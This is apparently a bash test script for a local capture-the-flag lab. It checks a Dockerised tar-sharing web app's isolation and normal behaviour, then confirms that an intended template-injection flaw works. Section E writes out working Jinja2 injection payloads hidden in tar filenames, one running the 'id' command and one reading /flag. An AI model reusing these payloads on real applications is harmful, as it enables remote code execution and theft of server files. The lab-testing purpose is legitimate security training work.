#!/usr/bin/env bash
set -euo pipefail

LEVEL_DIR="$(cd "$(dirname "$0")/.." && pwd)"
PORT="${LAB_PORT:-18330}"
BASE="http://127.0.0.1:$PORT"
FLAG="${LAB_FLAG:-flag{local_$(openssl rand -hex 16)}}"
export LAB_FLAG="$FLAG"
PASS=0
FAIL=0

check() {
  local name="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: %s | actual: %s\n' "$name" "$expected" "$actual"
  fi
}
check_true() {
  local name="$1" actual="$2"
  if [ "$actual" = "1" ]; then
    PASS=$((PASS+1)); printf '[PASS] %s\n' "$name"
  else
    FAIL=$((FAIL+1)); printf '[FAIL] %s | expected: 1 | actual: 0\n' "$name"
  fi
}
has() { if grep -q -- "$2" <<<"$1"; then echo 1; else echo 0; fi; }
code_of() { tail -n 1 <<<"$1"; }
body_of() { sed '$d' <<<"$1"; }
json_val() { python3 -c "import json,sys; print(json.loads(sys.stdin.read())$1)" 2>/dev/null || true; }

cleanup() {
  printf '[*] cleanup: docker compose down -v\n'
  docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null 2>&1 || true
}
trap cleanup EXIT

wait_ready() {
  local n=0
  until curl -sf "$BASE/healthz" >/dev/null 2>&1; do
    n=$((n+1))
    if [ "$n" -ge 60 ]; then
      printf '[FAIL] service not ready | expected: 200 | actual: timeout\n'
      exit 1
    fi
    sleep 1
  done
}

printf '[*] build and start level 30\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d --build >/dev/null
wait_ready

# ---------- A. service and isolation ----------
printf '[*] A. service and isolation\n'
HEALTH=$(curl -sS -w '\n%{http_code}' "$BASE/healthz")
check "healthz HTTP 200" "200" "$(code_of "$HEALTH")"
check_true "healthz status ok" "$(grep -q '"status".*"ok"' <<<"$(body_of "$HEALTH")" && echo 1 || echo 0)"
LOCAL_ADDR=$(ss -tln | grep ":$PORT " | awk '{print $4}' | head -1)
check "port bound only on loopback" "127.0.0.1:$PORT" "$LOCAL_ADDR"
PRIV=$(docker inspect quire-30 --format '{{.HostConfig.Privileged}}')
check "container not privileged" "false" "$PRIV"
MEM=$(docker inspect quire-30 --format '{{.HostConfig.Memory}}')
check_true "memory limit set" "$([ "$MEM" != "0" ] && echo 1 || echo 0)"
MOUNTS=$(docker inspect quire-30 --format '{{json .Mounts}}')
check_true "named data volume mounted" "$(has "$MOUNTS" '30-file-list_quire-30-data')"
check_true "no host path mounts" "$([ -z "$(grep -o '/home/\|/root/\|/etc/' <<<"$MOUNTS")" ] && echo 1 || echo 0)"

# ---------- B. pages and shell ----------
printf '[*] B. pages and shell\n'
for pg in "/" "/share"; do
  R=$(curl -sS -w '\n%{http_code}' "$BASE$pg")
  check "page $pg HTTP 200" "200" "$(code_of "$R")"
done
HOME_HTML=$(curl -sS "$BASE/")
check_true "sidebar rendered" "$(has "$HOME_HTML" 'qd-sidebar')"
check_true "empty shares hint shown" "$(has "$HOME_HTML" '还没有共享')"
SHARE_HTML=$(curl -sS "$BASE/share")
check_true "upload form present" "$(has "$SHARE_HTML" 'share-form')"
check_true "shared stylesheet served" "$(has "$(curl -sS "$BASE/static/quire.css")" '.qd-sidebar')"
check_true "shared script served" "$(has "$(curl -sS "$BASE/static/quire.js")" 'window.qd')"
LEAK=0
for pg in "/" "/share" "/healthz" "/static/quire.css" "/static/quire.js"; do
  B=$(curl -sS "$BASE$pg")
  if grep -qiE 'SSTI|CVE-|vulnerability|exploit|bypass|flag\{|/flag|render_template' <<<"$B"; then LEAK=1; fi
done
check "no spoiler keywords on pages/assets" "0" "$LEAK"

# ---------- C. normal business ----------
printf '[*] C. normal business\n'
TMPDIR=$(mktemp -d)
python3 - "$TMPDIR" <<'PY'
import sys, tarfile, io
d = sys.argv[1]
def add(t, name, text):
    data = text.encode()
    i = tarfile.TarInfo(name=name); i.size = len(data)
    t.addfile(i, io.BytesIO(data))
with tarfile.open(d + '/normal.tar', 'w') as t:
    add(t, 'readme.txt', 'hello quire 30')
    add(t, 'notes/todo.txt', 'nested note')
with tarfile.open(d + '/probe.tar', 'w') as t:
    add(t, '{{7*7}}', 'probe file body')
open(d + '/bad.tar', 'wb').write(b'not a tar at all')
PY
R=$(curl -sS -w '\n%{http_code}' -F "uploader=alice" -F "archive=@$TMPDIR/normal.tar" "$BASE/api/share")
check "normal tar upload HTTP 200" "200" "$(code_of "$R")"
TOKEN1=$(body_of "$R" | json_val "['share_token']")
check_true "share token returned" "$([ -n "$TOKEN1" ] && echo 1 || echo 0)"
VIEW1=$(curl -sS "$BASE/view/$TOKEN1")
check_true "view lists readme.txt" "$(has "$VIEW1" 'readme.txt')"
check_true "view lists notes dir" "$(has "$VIEW1" 'notes')"
check_true "view shows uploader" "$(has "$VIEW1" 'alice')"
check_true "view shows browse count 1" "$(has "$VIEW1" '浏览 1 次')"
VIEW1B=$(curl -sS "$BASE/view/$TOKEN1")
check_true "browse count increments" "$(has "$VIEW1B" '浏览 2 次')"
R=$(curl -sS "$BASE/read/$TOKEN1/readme.txt")
check "read returns file content" "hello quire 30" "$R"
R=$(curl -sS "$BASE/read/$TOKEN1/notes/todo.txt")
check "read nested file content" "nested note" "$R"
check_true "index lists share" "$(has "$(curl -sS "$BASE/")" 'alice')"
R=$(curl -sS -w '\n%{http_code}' "$BASE/search?q=alice")
check "search page HTTP 200" "200" "$(code_of "$R")"
check_true "search finds alice share" "$(has "$(body_of "$R")" 'alice')"

# ---------- D. boundary and negative controls ----------
printf '[*] D. boundary and negative controls\n'
R=$(curl -sS -w '\n%{http_code}' -X POST "$BASE/api/share")
check "missing file field HTTP 400" "400" "$(code_of "$R")"
check_true "missing file error is neutral" "$(has "$(body_of "$R")" '请选择要上传的归档')"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.tar;filename=normal.zip" "$BASE/api/share")
check "wrong extension HTTP 400" "400" "$(code_of "$R")"
check_true "wrong extension error is neutral" "$(has "$(body_of "$R")" '只支持 .tar')"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/bad.tar" "$BASE/api/share")
check "corrupt tar HTTP 400" "400" "$(code_of "$R")"
check_true "corrupt tar error is neutral" "$(has "$(body_of "$R")" '解包失败')"
R=$(curl -sS -w '\n%{http_code}' "$BASE/view/not-hex-token")
check "non hex share token HTTP 404" "404" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/view/0000000000000000")
check "unknown hex share HTTP 404" "404" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/read/$TOKEN1/..%2f..%2fflag")
check "read traversal rejected" "400" "$(code_of "$R")"
R=$(curl -sS -w '\n%{http_code}' "$BASE/read/$TOKEN1/nope.txt")
check "read missing file HTTP 404" "404" "$(code_of "$R")"
# 对照：同样的模板表达式走 request.args（搜索框）不被求值
R=$(curl -sS "$BASE/search?q=%7B%7B7*7%7D%7D")
check_true "search reflects expression literally" "$(grep -qF '{{7*7}}' <<<"$R" && echo 1 || echo 0)"
check_true "search does not evaluate expression" "$([ -z "$(grep -o '>49<\|：49' <<<"$R")" ] && echo 1 || echo 0)"

# ---------- E. exploit: filename template injection ----------
printf '[*] E. exploit: filename evaluated by template engine\n'
R=$(curl -sS -w '\n%{http_code}' -F "uploader=bob" -F "archive=@$TMPDIR/probe.tar" "$BASE/api/share")
check "probe tar upload HTTP 200" "200" "$(code_of "$R")"
TOKEN2=$(body_of "$R" | json_val "['share_token']")
VIEW2=$(curl -sS "$BASE/view/$TOKEN2")
check_true "view evaluates probe expression to 49" "$(grep -qE '>49<' <<<"$VIEW2" && echo 1 || echo 0)"
# 对照：同一文件名经 /read 端点返回原文，不求值
R=$(curl -sS "$BASE/read/$TOKEN2/%7B%7B7*7%7D%7D")
check "read returns probe file literally" "probe file body" "$R"
python3 - "$TMPDIR" <<'PY'
import sys, tarfile, io
d = sys.argv[1]
def add(t, name, text):
    data = text.encode()
    i = tarfile.TarInfo(name=name); i.size = len(data)
    t.addfile(i, io.BytesIO(data))
with tarfile.open(d + '/rce.tar', 'w') as t:
    add(t, "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", 'x')
with tarfile.open(d + '/flag.tar', 'w') as t:
    add(t, "{{lipsum.__globals__.__builtins__.open(lipsum.__globals__.__builtins__.chr(47)+'flag').read()}}", 'x')
PY
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/rce.tar" "$BASE/api/share")
check "rce tar upload HTTP 200" "200" "$(code_of "$R")"
TOKEN3=$(body_of "$R" | json_val "['share_token']")
VIEW3=$(curl -sS "$BASE/view/$TOKEN3")
check_true "request.application chain executes id" "$(grep -qE 'uid=[0-9]+' <<<"$VIEW3" && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/flag.tar" "$BASE/api/share")
check "flag tar upload HTTP 200" "200" "$(code_of "$R")"
TOKEN4=$(body_of "$R" | json_val "['share_token']")
VIEW4=$(curl -sS "$BASE/view/$TOKEN4")
check_true "rendered page contains flag" "$(has "$VIEW4" 'flag{')"
LEAKED=$(grep -oE 'flag\{[^}]*\}' <<<"$VIEW4" | head -1)
CONTAINER_FLAG=$(docker exec quire-30 cat /flag 2>/dev/null | tr -d '\r')
check "rendered flag matches container /flag" "$CONTAINER_FLAG" "$LEAKED"

# ---------- F. reset and retest ----------
printf '[*] F. reset and retest\n'
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" down -v >/dev/null
docker compose -f "$LEVEL_DIR/docker/docker-compose.yaml" up -d >/dev/null
wait_ready
HOME2=$(curl -sS "$BASE/")
check_true "shares gone after reset" "$(has "$HOME2" '还没有共享')"
check_true "share dirs gone after reset" "$([ -z "$(docker exec quire-30 sh -c 'ls /data/shares 2>/dev/null')" ] && echo 1 || echo 0)"
R=$(curl -sS -w '\n%{http_code}' -F "archive=@$TMPDIR/normal.tar" "$BASE/api/share")
check "reshare after reset HTTP 200" "200" "$(code_of "$R")"
check "healthz after reset" "200" "$(code_of "$(curl -sS -w '\n%{http_code}' "$BASE/healthz")")"

rm -rf "$TMPDIR"
printf '\n========== summary ==========\n'
printf 'pass: %d, fail: %d\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then exit 1; fi
